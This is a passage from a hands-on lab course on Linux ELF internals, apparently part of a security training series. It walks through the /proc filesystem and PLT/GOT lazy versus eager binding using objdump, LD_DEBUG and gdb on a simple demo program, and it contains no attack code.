    101a:       c3                      ret    
	
lab_adm@ubuntu:~/htb/elf_101$ objdump -s -j .fini -d ./program -M intel

./program:     file format elf64-x86-64

Contents of section .fini:
 12a8 f30f1efa 4883ec08 4883c408 c3        ....H...H....   

Disassembly of section .fini:
00000000000012a8 <.fini>:
    12a8:       f3 0f 1e fa             endbr64 
    12ac:       48 83 ec 08             sub    rsp,0x8
    12b0:       48 83 c4 08             add    rsp,0x8
    12b4:       c3                      ret  
```


# The Proc File System (procfs)
---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's SSH into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

---

The [proc filesystem](https://en.wikipedia.org/wiki/Procfs) (`procfs`) is a [synthetic/pseudo-filesystem](https://en.wikipedia.org/wiki/Synthetic_file_system) in Linux that does not store data on disk but instead `generates` it dynamically from the kernel. Each file or directory under `/proc` is tied to an internal kernel structure and backed by callbacks that assemble the requested information on demand. When a process opens one of these files, the kernel invokes the appropriate handler, which pulls data directly from its structures. Most entries are read-only, providing a live snapshot of kernel data, although some entries support writes that update kernel parameters. From a user perspective, `/proc` exposes the running system as a hierarchy of text files, with each process represented by a dedicated subdirectory `/proc/<pid>`. Reading these files is equivalent to querying kernel internals without specialized tools, which is why common utilities like `ps`, `top`, or `cat /proc/meminfo` simply parse and present data already available through procfs.

The `/proc` directory contains one directory per active process (named by its PID), as well as additional pseudo-files and directories providing system-wide information (e.g., `/proc/sys` and `/proc/net`). Listing the contents of `/proc` shows directories for each running process (identified by PID) and system-wide files like `cpuinfo` and `meminfo`. Each PID directory provides process-specific data, while global files expose kernel and system states.

```shell
lab_adm@ubuntu:~$ ls /proc

1     111   138   196   2118  2318  245  278   318   6127  6998  8000  883        bus          kallsyms     pagetypeinfo   version
10    112   14    197   214   2322  247  279   319   662   70    81    89         cgroups      kcore        partitions     version_signature
100   113   1400  198   215   2323  249  280   321   663   7002  82    9          cmdline      keys         pressure       vmallocinfo
1000  114   1405  199   216   233   251  281   333   664   7003  8315  90         consoles     key-users    sched_debug    vmstat
1002  115   15    1994  218   234   253  282   3581  665   71    84    91         cpuinfo      kmsg         schedstat      zoneinfo
101   116   151   1999  22    235   255  2820  359   666   713   8494  913        crypto       kpagecgroup  scsi
1012  117   16    200   221   236   257  283   4     676   714   85    92         devices      kpagecount   self
102   118   1533  20    223   237   260  2831  406   679   72    8556  93         diskstats    kpageflags   slabinfo
1021  119   16    201   2247  239   262  284   407   682   73    86    94         dma          loadavg      softirqs
103   12    17    202   2248  24    264  285   4199  683   74    87    947        driver       locks        stat
104   120   18    203   2252  240   266  286   4200  688   749   871   95         execdomains  mdstat       swaps
105   121   1825  2022  226   241   267  287   4201  689   75    872   96         fb           meminfo      sys
106   123   1834  204   227   2415  269  2871  4205  690   750   877   97         filesystems  misc         sysrq-trigger
107   124   1835  205   2270  242   270  288   464   691   76    878   98         fs           modules      sysvipc
108   1244  19    208   229   2421  272  289   497   692   77    879   99         interrupts   mounts       thread-self
109   1245  193   2088  23    243   274  2893  499   693   776   88    995        iomem        mpt          timer_list
11    125   194   21    230   2440  275  290   6     694   78    881   acpi       ioports      mtrr         tty
110   135   195   2117  231   2446  277  3     6073  695   8     882   buddyinfo  irq          net          uptime
```

`/proc/self` is a symbolic link that dynamically resolves to `/proc/<pid>` of the calling process, providing a self-referential view of its own state. 

```shell
lab_adm@ubuntu:~$ ls /proc/self

arch_status  cgroup      coredump_filter  exe      io         maps       mountstats  oom_adj        patch_state  sched      smaps         statm    timers
attr         clear_refs  cpuset           fd       limits     mem        net         oom_score      personality  schedstat  smaps_rollup  status   timerslack_ns
autogroup    cmdline     cwd              fdinfo   loginuid   mountinfo  ns          oom_score_adj  projid_map   sessionid  stack         syscall  uid_map
auxv         comm        environ          gid_map  map_files  mounts     numa_maps   pagemap        root         setgroups  stat          task     wchan
```

The command above lists the contents of `/proc/self/`, revealing files and directories that provide detailed information about the current process, such as its memory mappings (`maps`), open file descriptors (`fd`), and execution environment (`environ`). The following table describes the purpose of the most relevant entries within `/proc/self` or `/proc/<pid>`.

| Entry                  | Details |
|-------------------------|---------|
| `cmdline`               | Full command line (argv, `\0`-separated). |
| `cwd`                   | Symlink to the current working directory. |
| `environ`               | Process environment variables. |
| `exe`                   | Symlink to the executed binary. |
| `fd/`                   | Open file descriptors → symlinks to files/sockets/pipes. |
| `fdinfo/`               | Per-FD (File Descriptor) info: pos, flags. |
| `maps`                  | Virtual memory map (code, heap, stack, libs). |
| `mem`                   | Raw process memory (read/write via ptrace/root). |
| `mounts`                | Filesystems mounted (process view). |
| `mountinfo`             | Extended mount info (IDs, opts, namespaces). |
| `net/`                  | Network state (sockets, TCP, UDP, etc.). |
| `ns/`                   | Namespace handles (mnt, pid, uts, net, user…). |
| `numa_maps`             | NUMA placement of memory pages. |
| `oom_score`             | Value used by OOM killer (higher → more likely to be killed). |
| `root`                  | Symlink to process root (`chroot` aware). |
| `smaps`                 | Detailed memory stats per VMA (RSS, PSS, swap). |
| `stat`                  | Raw stats (PID, PPID, state, utime, stime, faults…). |
| `statm`                 | Memory stats (size, resident, shared, text, data). |
| `status`                | Human-readable summary (UIDs, GIDs, threads, mem). |
| `task/`                 | Subdirectories per thread (each like `/proc/[pid]/`). |
| `wchan`                 | Kernel function where the task sleeps. |


Note that files like `/proc/self/mem` are pseudo-files managed by the kernel's procfs filesystem. They don't have traditional filesystem attributes such as stable inodes, device numbers, or fixed paths. Instead, they are dynamically generated interfaces that provide access to process-specific information.

```shell
lab_adm@ubuntu:~$ cat /proc/self/maps

55c2d2929000-55c2d292b000 r--p 00000000 fd:00 572                        /usr/bin/cat
55c2d292b000-55c2d2930000 r-xp 00002000 fd:00 572                        /usr/bin/cat
55c2d2930000-55c2d2933000 r--p 00007000 fd:00 572                        /usr/bin/cat
55c2d2933000-55c2d2934000 r--p 00009000 fd:00 572                        /usr/bin/cat
55c2d2934000-55c2d2935000 rw-p 0000a000 fd:00 572                        /usr/bin/cat
55c2f344b000-55c2f346c000 rw-p 00000000 00:00 0                          [heap]
7fd287f49000-7fd287f6b000 rw-p 00000000 00:00 0 
7fd287f6b000-7fd288251000 r--p 00000000 fd:00 5036                       /usr/lib/locale/locale-archive
7fd288251000-7fd288273000 r--p 00000000 fd:00 3803                       /usr/lib/x86_64-linux-gnu/libc-2.31.so
7fd288273000-7fd2883eb000 r-xp 00022000 fd:00 3803                       /usr/lib/x86_64-linux-gnu/libc-2.31.so
7fd2883eb000-7fd288439000 r--p 0019a000 fd:00 3803                       /usr/lib/x86_64-linux-gnu/libc-2.31.so
7fd288439000-7fd28843d000 r--p 001e7000 fd:00 3803                       /usr/lib/x86_64-linux-gnu/libc-2.31.so
7fd28843d000-7fd28843f000 rw-p 001eb000 fd:00 3803                       /usr/lib/x86_64-linux-gnu/libc-2.31.so
7fd28843f000-7fd288445000 rw-p 00000000 00:00 0 
7fd28844f000-7fd288450000 r--p 00000000 fd:00 1389                       /usr/lib/x86_64-linux-gnu/ld-2.31.so
7fd288450000-7fd288473000 r-xp 00001000 fd:00 1389                       /usr/lib/x86_64-linux-gnu/ld-2.31.so
7fd288473000-7fd28847b000 r--p 00024000 fd:00 1389                       /usr/lib/x86_64-linux-gnu/ld-2.31.so
7fd28847c000-7fd28847d000 r--p 0002c000 fd:00 1389                       /usr/lib/x86_64-linux-gnu/ld-2.31.so
7fd28847d000-7fd28847e000 rw-p 0002d000 fd:00 1389                       /usr/lib/x86_64-linux-gnu/ld-2.31.so
7fd28847e000-7fd28847f000 rw-p 00000000 00:00 0 
7ffcd175c000-7ffcd177d000 rw-p 00000000 00:00 0                          [stack]
7ffcd17d6000-7ffcd17d9000 r--p 00000000 00:00 0                          [vvar]
7ffcd17d9000-7ffcd17da000 r-xp 00000000 00:00 0                          [vdso]
ffffffffff600000-ffffffffff601000 --xp 00000000 00:00 0                  [vsyscall]
```

The `/proc/self/maps` file shows the memory mappings of the `cat` process, detailing the address ranges, permissions, and associated files or regions (e.g., `/usr/bin/cat`, `libc-2.31.so`, `[stack]`, `[vdso]`). Each line specifies a memory segment’s start and end addresses, permissions (read, write, execute), and whether it’s backed by a file or a special region.

Note that regions marked with `[**]` (like `[stack]`, `[heap]`, `[vdso]`, `[vvar]`) are special memory areas created by the kernel or runtime, not tied to actual files on disk.

- `[vsyscall]`: A fixed, read-only memory region mapped by the kernel that handles fast system calls on older Linux kernel versions for commonly used syscalls such as `gettimeofday`. It is always mapped at a constant address (`ffffffffff600000`). It is no longer used on newer Linux kernels and has been replaced gradually by the `vDSO` around kernel version `2.6.37`. An analogy can be made with the `KUSER_SHARED_DATA` structure, which is also located at a fixed address (up to Windows 10, not in Windows 11) and is shared between user mode and the kernel, both of which have access to it.

- `[vdso]`: A memory region mapped by the kernel into each user-space process that provides fast access to certain kernel functionalities, such as time-related syscalls (`gettimeofday`, `clock_gettime`, `getcpu`, `time`, `clock_getres`) that are frequently requested without performing a full context switch. It replaced `vsyscall` on newer kernels.

- `[stack]`: A contiguous memory region in each process used for storing function call frames, local variables, and return addresses. It grows and shrinks automatically as functions are called and return.

- `[vvar]`: A read-only memory region mapped by the kernel that provides user-space access to certain variable kernel data, such as current time and CPU frequency.

- `[heap]`: Used for dynamic memory allocation and managed by the runtime library (e.g., `malloc`, `free`). The heap grows and shrinks at runtime as memory is allocated and freed.

- `/usr/lib/x86_64-linux-gnu/ld-2.31.so`: The dynamic linker/loader for ELF executables on Linux, responsible for `loading shared libraries`, `resolving symbols`, and `relocating code` at program startup.

- `/usr/lib/x86_64-linux-gnu/libc-2.31.so`: The [GNU C Library](https://en.wikipedia.org/wiki/Glibc), providing standard C functions for user-space applications.

The `/proc/self/map_files/` directory lists symlinks to files mapped into the `ls` process’s memory, such as the `ls` binary, shared libraries like `libc-2.31.so`, and other dependencies. Each symlink corresponds to a memory region from `/proc/self/maps`, providing a direct link to the file backing each mapping.

```shell
lab_adm@ubuntu:~$ ls -laSh /proc/self/map_files/

total 0
lr-------- 1 root root 64 Sep 11 15:55 558ac8dab000-558ac8daf000 -> /usr/bin/ls
lr-------- 1 root root 64 Sep 11 15:55 558ac8daf000-558ac8dc3000 -> /usr/bin/ls
lr-------- 1 root root 64 Sep 11 15:55 558ac8dc3000-558ac8dcc000 -> /usr/bin/ls
lr-------- 1 root root 64 Sep 11 15:55 558ac8dcd000-558ac8dce000 -> /usr/bin/ls
lr-------- 1 root root 64 Sep 11 15:55 558ac8dce000-558ac8dcf000 -> /usr/bin/ls
lr-------- 1 root root 64 Sep 11 15:55 7fc2747a2000-7fc2747a5000 -> /usr/lib/x86_64-linux-gnu/libnss_files-2.31.so
lr-------- 1 root root 64 Sep 11 15:55 7fc2747a5000-7fc2747ac000 -> /usr/lib/x86_64-linux-gnu/libnss_files-2.31.so
lr-------- 1 root root 64 Sep 11 15:55 7fc2747ac000-7fc2747ae000 -> /usr/lib/x86_64-linux-gnu/libnss_files-2.31.so
lr-------- 1 root root 64 Sep 11 15:55 7fc2747ae000-7fc2747af000 -> /usr/lib/x86_64-linux-gnu/libnss_files-2.31.so
lr-------- 1 root root 64 Sep 11 15:55 7fc2747af000-7fc2747b0000 -> /usr/lib/x86_64-linux-gnu/libnss_files-2.31.so
lr-------- 1 root root 64 Sep 11 15:55 7fc2747c0000-7fc274aa6000 -> /usr/lib/locale/locale-archive
lr-------- 1 root root 64 Sep 11 15:55 7fc274aa8000-7fc274aae000 -> /usr/lib/x86_64-linux-gnu/libpthread-2.31.so
lr-------- 1 root root 64 Sep 11 15:55 7fc274aae000-7fc274abf000 -> /usr/lib/x86_64-linux-gnu/libpthread-2.31.so
lr-------- 1 root root 64 Sep 11 15:55 7fc274abf000-7fc274ac5000 -> /usr/lib/x86_64-linux-gnu/libpthread-2.31.so
lr-------- 1 root root 64 Sep 11 15:55 7fc274ac5000-7fc274ac6000 -> /usr/lib/x86_64-linux-gnu/libpthread-2.31.so

<SNIP>
```

The `xxd /proc/self/exe` command dumps the first bytes of the current process’s executable, accessed via the `/proc/self/exe` symlink, showing the ELF magic number (`7f 45 4c 46`). This confirms that `/proc/self/exe` points to the process’s binary, allowing direct access to its file contents.

```shell
lab_adm@ubuntu:~$ xxd /proc/self/exe | head -n 2

00000000: 7f45 4c46 0201 0100 0000 0000 0000 0000  .ELF............
00000010: 0300 3e00 0100 0000 f027 0000 0000 0000  ..>......'......
```

The `/proc/self/syscall` file shows the current system call being executed by the process, including the [system call number](https://syscalls.w3challs.com/?arch=x86_64) and its arguments:

```shell
lab_adm@ubuntu:~$ cat /proc/self/syscall

0 0x3 0x7ff2e40a6000 0x20000 0x22 0x7ff2e40a5010 0x0 0x7ffe1bdd8038 0x7ff2e44bb1f2
```

The following drawing depicts the structure of the `syscall` contents at the respective positions.

![Diagram of /proc/[pid]/syscall showing registers/fields in order: syscall number 0, first arg 0x3, second 0x7f31e57ef000, third 0x200000, fourth 0x22, fifth 0x7f31e57ee010, sixth 0x0, stack pointer (RSP) 0x7ffc5ae531e8, instruction pointer (RIP) 0x7f31e5c0d1f2. Labels mark “1st–6th arg,” “System Call Number,” “Stack Pointer (RSP),” and “Instruction Pointer (RIP).”](images/module-316-005.png)

`/proc/self/stack` provides the kernel stack trace of the current process, showing the call stack during a `read` operation on a procfs file. This is useful for debugging, as it reveals the kernel functions involved in handling the process’s current action or the sequence of functions that led to a specific system call.

```shell
lab_adm@ubuntu:~$ sudo cat /proc/self/stack

[<0>] proc_pid_stack+0x96/0xf0
[<0>] proc_single_show+0x4f/0xb0
[<0>] seq_read+0xdc/0x490
[<0>] __vfs_read+0x1b/0x40
[<0>] vfs_read+0xab/0x160
[<0>] ksys_read+0x67/0xe0
[<0>] __x64_sys_read+0x1a/0x20
[<0>] do_syscall_64+0x57/0x190
[<0>] entry_SYSCALL_64_after_hwframe+0x61/0xc6
```

`/proc/self/environ` lists the environment variables of the current process, such as `SHELL` and `PWD`, in a null-separated format. This provides insight into the process’s execution environment, which is useful for debugging or auditing.

```shell
lab_adm@ubuntu:~$ cat /proc/self/environ

SHELL=/bin/bashCOLORTERM=truecolorTERM_PROGRAM_VERSION=1.103.2PWD=/home/lab_adm/htb/elf_101LOGNAME=lab_admXDG_SESSION_TYPE=ttyMOTD_SHOWN=pamHOME=/home/lab_adm <SNIP>
```

`/proc/self/smaps` provides detailed memory usage statistics for the `ld-2.31.so` mapping, including size, resident set size (RSS), and shared/private memory breakdowns. This helps analyze the memory footprint of the dynamic linker in the process.

```shell
lab_adm@ubuntu:~$ cat /proc/self/smaps | grep  /usr/lib/x86_64-linux-gnu/ld-2.31.so -A 22

7f5c32c6e000-7f5c32c6f000 r--p 00000000 fd:00 1389                       /usr/lib/x86_64-linux-gnu/ld-2.31.so
Size:                  4 kB
KernelPageSize:        4 kB
MMUPageSize:           4 kB
Rss:                   4 kB
Pss:                   0 kB
Shared_Clean:          4 kB
Shared_Dirty:          0 kB
Private_Clean:         0 kB
Private_Dirty:         0 kB
Referenced:            4 kB
Anonymous:             0 kB
LazyFree:              0 kB
AnonHugePages:         0 kB
ShmemPmdMapped:        0 kB
FilePmdMapped:        0 kB
Shared_Hugetlb:        0 kB
Private_Hugetlb:       0 kB
Swap:                  0 kB
SwapPss:               0 kB
Locked:                0 kB
THPeligible:            0

<SNIP>
```


# Dynamic PLT/GOT Inspection & Parsing - Part 1
---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's SSH into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **program.c**: `/home/lab_adm/htb/elf_101/program.c`
- **program**: `/home/lab_adm/htb/elf_101/program`

---

## Eager Binding vs Lazy Binding 

Eager binding and lazy binding are two strategies used by dynamic linkers to `resolve` function addresses from shared libraries. Eager binding resolves all external symbols as soon as the program is loaded, ensuring that missing symbols are detected early and calls are direct at runtime, but at the cost of `slower startup`. Lazy binding delays resolution until the first time a function is actually `called`, which makes startup `faster` and avoids resolving unused functions, but adds a small overhead on the first call.

This section's purpose is to dynamically analyze these two resolution modes, gain a better understanding of how PLT (Procedure Linkage Table) / GOT (Global Offset Table) structures and their extensions are organized and how they operate. This will be useful later when we will get to exploit them for injection and hijacking purposes.

Let's take a very simple example. The following program (`~/htb/elf_101/program.c`) calls four different functions from the C standard library (`libc`): `printf`, `puts`, `strlen`, and `getpid`.

```c
#include <stdio.h>
#include <string.h>
#include <unistd.h>

int main() {
    printf("Program started!\n");

    puts("Hello from puts!");

    const char *msg = "Lazy binding demo";
    size_t len = strlen(msg);
    printf("Length of message = %zu\n", len);

    pid_t pid = getpid();
    printf("Process ID = %d\n", pid);

    return 0;
}
```

### Eager Binding

First, let's compile this program so that linking is done in eager binding mode, meaning that all function addresses are resolved at once.

```shell
lab_adm@ubuntu:~/htb/elf_101$ gcc program.c -o program
```

The `BIND_NOW` flag indicates that the program is linked for eager binding, so all dynamic symbols should be resolved immediately at startup rather than on their first use.

```shell
lab_adm@ubuntu:~/htb/elf_101$ readelf -d program  | grep "FLAGS)"
 0x000000000000001e (FLAGS)              BIND_NOW
```

On Linux, the [LD_DEBUG](https://man7.org/linux/man-pages/man8/ld.so.8.html) environment variable allows tracing the dynamic linker’s activity, showing detailed information about how shared libraries are loaded, symbol resolution, and other aspects. Setting `LD_DEBUG=bindings` makes the dynamic linker print information specifically about symbol bindings, showing when and how each function or variable from shared libraries is resolved during program execution.

Let's run `./program` using the `LD_DEBUG=bindings` environment variable.

```shell
lab_adm@ubuntu:~/htb/elf_101$ LD_DEBUG=bindings ./program

    586136:     binding file linux-vdso.so.1 [0] to linux-vdso.so.1 [0]: normal symbol `__vdso_clock_gettime' [LINUX_2.6]
    586136:     binding file linux-vdso.so.1 [0] to linux-vdso.so.1 [0]: normal symbol `__vdso_gettimeofday' [LINUX_2.6]
    586136:     binding file linux-vdso.so.1 [0] to linux-vdso.so.1 [0]: normal symbol `__vdso_time' [LINUX_2.6]
  	
	<SNIP>
	
    586136:     binding file ./program [0] to /lib/x86_64-linux-gnu/libc.so.6 [0]: normal symbol `puts' [GLIBC_2.2.5]			<-----
    586136:     binding file ./program [0] to /lib/x86_64-linux-gnu/libc.so.6 [0]: normal symbol `getpid' [GLIBC_2.2.5]		<-----
    586136:     binding file ./program [0] to /lib/x86_64-linux-gnu/libc.so.6 [0]: normal symbol `strlen' [GLIBC_2.2.5]		<-----
    586136:     binding file ./program [0] to /lib/x86_64-linux-gnu/libc.so.6 [0]: normal symbol `printf' [GLIBC_2.2.5]		<-----
    586136:     binding file /lib64/ld-linux-x86-64.so.2 [0] to /lib64/ld-linux-x86-64.so.2 [0]: normal symbol `_r_debug' [GLIBC_2.2.5]
    586136:     binding file /lib64/ld-linux-x86-64.so.2 [0] to /lib/x86_64-linux-gnu/libc.so.6 [0]: normal symbol `free' [GLIBC_2.2.5]
	
	<SNIP>
	
    586136:
    586136:     calling init: /lib/x86_64-linux-gnu/libc.so.6
    586136:
    586136:
    586136:     initialize program: ./program
    586136:
    586136:
    586136:     transferring control: ./program
    586136:
    586136:     binding file /lib/x86_64-linux-gnu/libc.so.6 [0] to /lib64/ld-linux-x86-64.so.2 [0]: normal symbol `_dl_find_dso_for_object' [GLIBC_PRIVATE]
    586136:     binding file /lib/x86_64-linux-gnu/libc.so.6 [0] to /lib64/ld-linux-x86-64.so.2 [0]: normal symbol `__tunable_get_val' [GLIBC_PRIVATE]
	
	<SNIP>
	
	Program started!
	Hello from puts!
	Length of message = 17
	Process ID = 587268

    587268:
    587268:     calling fini: ./program [0]
    587268:
```

All function addresses were resolved eagerly at program startup. The dynamic linker immediately matched each undefined symbol in `./program` to its actual addresses in `libc.so.6` and other shared libraries. 

The program output also reflects the call order of `printf`, `puts`, `strlen`, and `getpid`. All these function addresses were resolved by the dynamic linker `before the program started running`, so each call could execute immediately without any additional symbol resolution

### Lazy Binding 

Now let's see what happens in lazy binding mode. To properly enforce lazy binding for the binaries we compile, we specify the `-Wl,-z,lazy` option in `gcc`:

```shell
lab_adm@ubuntu:~/htb/elf_101$ gcc program.c -o program -Wl,-z,lazy
```

Similarly, we set the `LD_DEBUG=bindings` environment variable for `./program` to observe the order in which functions are linked before they are called.

```shell
lab_adm@ubuntu:~/htb/elf_101$ LD_DEBUG=bindings ./program

lab_adm@ubuntu:~/htb/elf_101$ LD_DEBUG=bindings ./program 
    588925:     binding file linux-vdso.so.1 [0] to linux-vdso.so.1 [0]: normal symbol `__vdso_clock_gettime' [LINUX_2.6]
    588925:     binding file linux-vdso.so.1 [0] to linux-vdso.so.1 [0]: normal symbol `__vdso_gettimeofday' [LINUX_2.6]
 
 	<SNIP>
	
    588925:
    588925:     calling init: /lib/x86_64-linux-gnu/libc.so.6
    588925:
    588925:
    588925:     initialize program: ./program
    588925:
    588925:
    588925:     transferring control: ./program
    588925:
    588925:     binding file ./program [0] to /lib/x86_64-linux-gnu/libc.so.6 [0]: normal symbol `puts' [GLIBC_2.2.5] <-----
    588925:     binding file /lib/x86_64-linux-gnu/libc.so.6 [0] to /lib64/ld-linux-x86-64.so.2 [0]: normal symbol `_dl_find_dso_for_object' [GLIBC_PRIVATE]
    588925:     binding file /lib/x86_64-linux-gnu/libc.so.6 [0] to /lib64/ld-linux-x86-64.so.2 [0]: normal symbol `__tunable_get_val' [GLIBC_PRIVATE]
Program started!
Hello from puts!
    588925:     binding file ./program [0] to /lib/x86_64-linux-gnu/libc.so.6 [0]: normal symbol `strlen' [GLIBC_2.2.5] <-----
    588925:     binding file ./program [0] to /lib/x86_64-linux-gnu/libc.so.6 [0]: normal symbol `printf' [GLIBC_2.2.5] <-----
Length of message = 17
    588925:     binding file ./program [0] to /lib/x86_64-linux-gnu/libc.so.6 [0]: normal symbol `getpid' [GLIBC_2.2.5] <-----
Process ID = 588925
    588925:
    588925:     calling fini: ./program [0]
    588925:
```

We notice something interesting here, specifically that the resolution of function addresses happens progressively as the functions are invoked. This is exactly what lazy binding does, as shown in the trace: `puts`, `strlen`, and `printf` are only resolved at the moment they are first called, rather than during program startup.

#### PLT & GOT Sections

Let's keep our ELF compiled in lazy binding mode. Two structures are involved in the dynamic resolution of addresses: the `Procedure Linkage Table (PLT)` and the `Global Offset Table (GOT)`. These structures work together to redirect function calls to their proper addresses depending on when they are invoked. Let us look more closely at how they operate by disassembling the sections where they are located. We will start by examining the `.plt` section with `objdump` by following the Intel syntax.

```shell
lab_adm@ubuntu:~/htb/elf_101$ objdump -s -j .plt -d ./program -M intel

./program:     file format elf64-x86-64

Contents of section .plt:
 1020 ff35e22f 0000f2ff 25e32f00 000f1f00  .5./....%./.....
 1030 f30f1efa 68000000 00f2e9e1 ffffff90  ....h...........
 1040 f30f1efa 68010000 00f2e9d1 ffffff90  ....h...........
 1050 f30f1efa 68020000 00f2e9c1 ffffff90  ....h...........
 1060 f30f1efa 68030000 00f2e9b1 ffffff90  ....h...........

Disassembly of section .plt:

0000000000001020 <.plt>:
    1020:       ff 35 e2 2f 00 00       push   QWORD PTR [rip+0x2fe2]        # 4008 <_GLOBAL_OFFSET_TABLE_+0x8>
    1026:       f2 ff 25 e3 2f 00 00    bnd jmp QWORD PTR [rip+0x2fe3]        # 4010 <_GLOBAL_OFFSET_TABLE_+0x10>
    102d:       0f 1f 00                nop    DWORD PTR [rax]
    1030:       f3 0f 1e fa             endbr64 
    1034:       68 00 00 00 00          push   0x0
    1039:       f2 e9 e1 ff ff ff       bnd jmp 1020 <.plt>
    103f:       90                      nop
	1040:       f3 0f 1e fa             endbr64 
    1044:       68 01 00 00 00          push   0x1
    1049:       f2 e9 d1 ff ff ff       bnd jmp 1020 <.plt>
    104f:       90                      nop
	1050:       f3 0f 1e fa             endbr64 
    1054:       68 02 00 00 00          push   0x2
    1059:       f2 e9 c1 ff ff ff       bnd jmp 1020 <.plt>
    105f:       90                      nop
	1060:       f3 0f 1e fa             endbr64 
    1064:       68 03 00 00 00          push   0x3
    1069:       f2 e9 b1 ff ff ff       bnd jmp 1020 <.plt>
    106f:       90                      nop
```

Four stubs, each starting with the `endbr64` instruction, perform a push of what appears to be an identifier for a jump to the stub located at offset `0x1020`. This stub, in turn, performs a push of an address stored in the GOT and an unconditional jump to an address within the same structure.

This is used for dynamic linking. When the function is called for the `first time`, the push passes the GOT entry to the dynamic linker, which then resolve the actual address of the function and update the GOT. This may not seem entirely clear, but we will perform a dynamic analysis later to better explain this process.

To support [Control-flow Enforcement Technology (CET)](https://lpc.events/event/2/contributions/147/attachments/72/83/CET-LPC-2018.pdf) and [Indirect Branch Tracking (IBT)](https://en.wikipedia.org/wiki/Indirect_branch_tracking) integration in modern Linux kernels, a new section, `.plt.sec`, serves as an extension of the traditional `.plt` section, enabling compatibility with these mitigation mechanisms. Notably, the [endbr64](https://edc.intel.com/content/www/us/en/design/ipla/software-development-platforms/client/platforms/alder-lake-desktop/12th-generation-intel-core-processors-datasheet-volume-1-of-2/010/indirect-branch-tracking/) instruction that we observe in the decompiled code ensures compatibility by marking the stubs as valid indirect branch targets.

Let's examine how interaction with the `.plt.sec` occurs during the process of resolving a function's address in a program that includes the `.plt.sec` section. The program `/home/htb/elf_101/program` includes the `.plt.sec` section, so we will use it to examine how this section is leveraged during address resolutions.

```shell
lab_adm@ubuntu:~/htb/elf_101$ objdump -s -j .plt.sec -d ./program -M intel

./program:     file format elf64-x86-64

Contents of section .plt.sec:
 1080 f30f1efa f2ff258d 2f00000f 1f440000  ......%./....D..
 1090 f30f1efa f2ff2585 2f00000f 1f440000  ......%./....D..
 10a0 f30f1efa f2ff257d 2f00000f 1f440000  ......%}/....D..
 10b0 f30f1efa f2ff2575 2f00000f 1f440000  ......%u/....D..

Disassembly of section .plt.sec:

0000000000001080 <puts@plt>:
    1080:       f3 0f 1e fa             endbr64 
    1084:       f2 ff 25 8d 2f 00 00    bnd jmp QWORD PTR [rip+0x2f8d]        # 4018 <puts@GLIBC_2.2.5>
    108b:       0f 1f 44 00 00          nop    DWORD PTR [rax+rax*1+0x0]

0000000000001090 <getpid@plt>:
    1090:       f3 0f 1e fa             endbr64 
    1094:       f2 ff 25 85 2f 00 00    bnd jmp QWORD PTR [rip+0x2f85]        # 4020 <getpid@GLIBC_2.2.5>
    109b:       0f 1f 44 00 00          nop    DWORD PTR [rax+rax*1+0x0]

00000000000010a0 <strlen@plt>:
    10a0:       f3 0f 1e fa             endbr64 
    10a4:       f2 ff 25 7d 2f 00 00    bnd jmp QWORD PTR [rip+0x2f7d]        # 4028 <strlen@GLIBC_2.2.5>
    10ab:       0f 1f 44 00 00          nop    DWORD PTR [rax+rax*1+0x0]

00000000000010b0 <printf@plt>:
    10b0:       f3 0f 1e fa             endbr64 
    10b4:       f2 ff 25 75 2f 00 00    bnd jmp QWORD PTR [rip+0x2f75]        # 4030 <printf@GLIBC_2.2.5>
    10bb:       0f 1f 44 00 00          nop    DWORD PTR [rax+rax*1+0x0]
```

In the `.plt.sec` structure, we can clearly identify four stubs corresponding to the symbols of the four functions used by the recently compiled ELF `program`: `puts`, `getpid`, `strlen`, and `printf`.

The `.got` structure appears empty and is populated at runtime by the dynamic linker.

```shell
lab_adm@ubuntu:~/htb/elf_101$ objdump -s -j .got -d ./program -M intel

./program:     file format elf64-x86-64

Contents of section .got:
 3fd8 00000000 00000000 00000000 00000000  ................
 3fe8 00000000 00000000 00000000 00000000  ................
 3ff8 00000000 00000000                    ........        

Disassembly of section .got:

0000000000003fd8 <.got>:
        ...
```

The same goes for the `.plt.got` function, which does not provide any insights when statically analyzed.

```shell
lab_adm@ubuntu:~/htb/elf_101$ objdump -s -j .plt.got -d ./program -M intel

./program:     file format elf64-x86-64

Contents of section .plt.got:
 1070 f30f1efa f2ff257d 2f00000f 1f440000  ......%}/....D..

Disassembly of section .plt.got:

0000000000001070 <__cxa_finalize@plt>:
    1070:       f3 0f 1e fa             endbr64 
    1074:       f2 ff 25 7d 2f 00 00    bnd jmp QWORD PTR [rip+0x2f7d]        # 3ff8 <__cxa_finalize@GLIBC_2.2.5>
    107b:       0f 1f 44 00 00          nop    DWORD PTR [rax+rax*1+0x0]
```

By statically examining these three structures, we can view their static content, but we cannot determine their functionality or interactions. Instead, we will dynamically analyze them with `gdb`, tracing a function call from its invocation in the main function to the resolution of its symbol to an address. 

Let's start by running the program in debug mode from gdb and setting a breakpoint on `puts@plt`. We also instruct the debugger to follow the Intel's syntax during disassembly.

```shell
lab_adm@ubuntu:~/htb/elf_101$ gdb -q ./program
Reading symbols from ./program...
(No debugging symbols found in ./program)

(gdb) set disassembly-flavor intel

(gdb) break puts@plt
Breakpoint 1 at 0x1080
````

We then continue the program execution through the debugger, which pauses when the breakpoint is hit:

```shell
(gdb) r
Starting program: /home/lab_adm/htb/elf_101/program 

Breakpoint 1, 0x0000555555555080 in puts@plt ()
```

This is the very first call to the `puts` function. Let's disassemble the memory pointed to by the instruction pointer (`RIP`), which can be accessed via `$pc`.

```shell
(gdb) disas $pc
Dump of assembler code for function puts@plt:
=> 0x0000555555555080 <+0>:     endbr64 
   0x0000555555555084 <+4>:     bnd jmp QWORD PTR [rip+0x2f8d]        # 0x555555558018 <puts@got.plt>
   0x000055555555508b <+11>:    nop    DWORD PTR [rax+rax*1+0x0]
End of assembler dump.
```

